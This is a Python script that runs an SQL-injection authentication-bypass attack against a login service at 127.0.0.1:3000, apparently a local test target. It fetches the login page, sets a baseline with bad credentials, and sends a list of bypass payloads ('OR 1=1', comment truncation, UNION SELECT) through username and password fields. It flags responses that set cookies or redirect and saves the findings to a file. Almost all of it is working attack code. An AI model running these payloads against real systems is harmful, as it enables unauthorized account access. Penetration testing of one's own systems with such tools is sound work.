#!/usr/bin/env python3
import requests
import re
import json
from urllib.parse import quote

TARGET_LOGIN = "http://127.0.0.1:3000/login"
TARGET_AUTH = "http://127.0.0.1:3000/auth"  # Common auth endpoint

def fetch_page(url):
    """Fetch page and return response details"""
    try:
        resp = requests.get(url, timeout=5, allow_redirects=False)
        return {
            'status': resp.status_code,
            'length': len(resp.content),
            'cookies': dict(resp.cookies),
            'content': resp.text[:2000],
            'headers': dict(resp.headers)
        }
    except Exception as e:
        return {'error': str(e)}

def extract_form_fields(html):
    """Extract potential form field names from HTML"""
    # Look for input name attributes
    name_patterns = [
        r'name="([a-zA-Z0-9_]+)"',
        r'\["name":\s*["\']([^"\']+)["\']\]',
    ]
    fields = {}
    for pattern in name_patterns:
        matches = re.findall(pattern, html)
        if matches:
            fields['name_fields'] = list(set(matches))
    return fields

def test_login(username, password):
    """Test login with given credentials"""
    # Try common endpoints and methods
    payloads = [
        ('POST', '/login', {'user': username, 'pass': password}),
        ('POST', '/login', {'username': username, 'password': password}),
        ('POST', '/auth', {'user': username, 'pass': password}),
        ('POST', '/api/login', {'username': username, 'password': password}),
    ]
    
    for method, endpoint, data in payloads:
        url = f"http://127.0.0.1:3000{endpoint}"
        try:
            resp = requests.post(url, json=data if '/api' in endpoint else data, 
                               timeout=5, allow_redirects=False)
            return {
                'url': url,
                'status': resp.status_code,
                'length': len(resp.content),
                'cookies': dict(resp.cookies),
                'headers': dict(resp.headers),
                'is_redirect': 300 <= resp.status_code < 400
            }
        except Exception as e:
            continue
    return None

print("=" * 60)
print("SQL INJECTION AUTHENTICATION BYPASS TEST - v2")
print("=" * 60)

# Step 1: Analyze login page
print("\n[STEP 1] Fetching and analyzing login page...")
login_page = fetch_page(TARGET_LOGIN)
if 'error' in login_page:
    print(f"ERROR: {login_page['error']}")
else:
    print(f"Status: {login_page['status']}")
    print(f"Length: {login_page['length']} bytes")
    print(f"Cookies: {login_page['cookies']}")
    
    fields = extract_form_fields(login_page['content'])
    if fields:
        print(f"Potential form fields: {fields}")

# Step 2: Test baseline authentication
print("\n[STEP 2] Testing baseline (known bad credentials)...")
baseline = test_login("baduser", "badpass")
if baseline:
    print(f"Baseline - Status: {baseline['status']}, Length: {baseline['length']}")
else:
    print("Could not determine auth endpoint")
    baseline = {'status': 401, 'length': 500}  # Fallback

# Step 3: SQL Injection test payloads
print("\n[STEP 3] Testing SQL injection authentication bypass...")
print("Looking for DIFFERENTIAL responses (different length/cookies/status)...")

sqli_payloads = [
    ("' OR '1'='1", "dummy", "Classic OR bypass with quotes"),
    ("admin'--", "", "Comment out password field"),
    ("' or 1=1 #", "", "SQL comment with hash"),
    ("admin'/*comment", "", "Block comment"),
    ("' UNION SELECT NULL,NULL--", "dummy", "UNION-based attack"),
    ("' OR EXISTS(SELECT 1)--", "", "EXISTS bypass"),
]

successes = []
for username, password, desc in sqli_payloads:
    result = test_login(username, password)
    if result:
        is_diff = (
            result['status'] != baseline.get('status', 0) or 
            abs(result['length'] - baseline.get('length', 0)) > 100
        )
        has_cookie = bool(result.get('cookies'))
        is_redirect = result.get('is_redirect', False)
        
        status_marker = "[DIFFERENT]" if is_diff else ""
        cookie_marker = "[COOKIE]" if has_cookie else ""
        redirect_marker = "[REDIRECT]" if is_redirect else ""
        
        print(f"  {desc}:")
        print(f"    Status: {result['status']}, Length: {result['length']} {status_marker} {cookie_marker} {redirect_marker}")
        
        if has_cookie or is_redirect or (is_diff and result['length'] > baseline.get('length', 0)):
            successes.append({
                'payload': f"user='{username}' pass='{password}'",
                'desc': desc,
                'result': result
            })
            print(f"    >>> POTENTIAL SUCCESS - Cookie: {result['cookies']}")

# Step 4: Try username-only injection (bypass password)
print("\n[STEP 4] Testing password field bypass...")
pass_bypass = [
    "' OR '1'='1'--",
    "' or ''='", 
    "x' --",
]

for p in pass_bypass:
    result = test_login("admin", p)
    if result:
        is_diff = (
            result['status'] != baseline.get('status', 0) or 
            abs(result['length'] - baseline.get('length', 0)) > 100
        )
        has_cookie = bool(result.get('cookies'))
        print(f"  admin / '{p}': Status {result['status']}, Len {result['length']}", end="")
        if has_cookie:
            print(" [COOKIE SET]")
            successes.append({
                'payload': f"user='admin' pass='{p}'",
                'desc': 'Password bypass',
                'result': result
            })
        else:
            print()

# Summary
print("\n" + "=" * 60)
print("SUMMARY")
print("=" * 60)
if successes:
    print(f"POTENTIAL VULNERABILITIES FOUND: {len(successes)}")
    for i, s in enumerate(successes):
        print(f"\n[{i+1}] {s['desc']}")
        print(f"    Payload: {s['payload']}")
        print(f"    Cookies: {s['result'].get('cookies', {})}")
else:
    print("No clear SQL injection authentication bypass detected.")
    print("Note: All requests returned 200 - application may handle auth differently.")

# Save results
with open('/tmp/sqli_findings.txt', 'w') as f:
    f.write("SQL Injection Testing Results\n")
    f.write("=" * 50 + "\n")
    f.write(f"Target: {TARGET_LOGIN}\n")
    if successes:
        f.write(f"VULNERABILITIES FOUND: {len(successes)}\n\n")
        for s in successes:
            f.write(f"Payload: {s['payload']}\n")
            f.write(f"Description: {s['desc']}\n")
            f.write(f"Response Cookies: {s['result'].get('cookies')}\n")
            f.write("-" * 40 + "\n")
    else:
        f.write("No definitive vulnerabilities confirmed.\n")
        f.write("Recommend further testing with Burp Suite or manual analysis.\n")

print(f"\n[*] Results saved to /tmp/sqli_findings.txt")
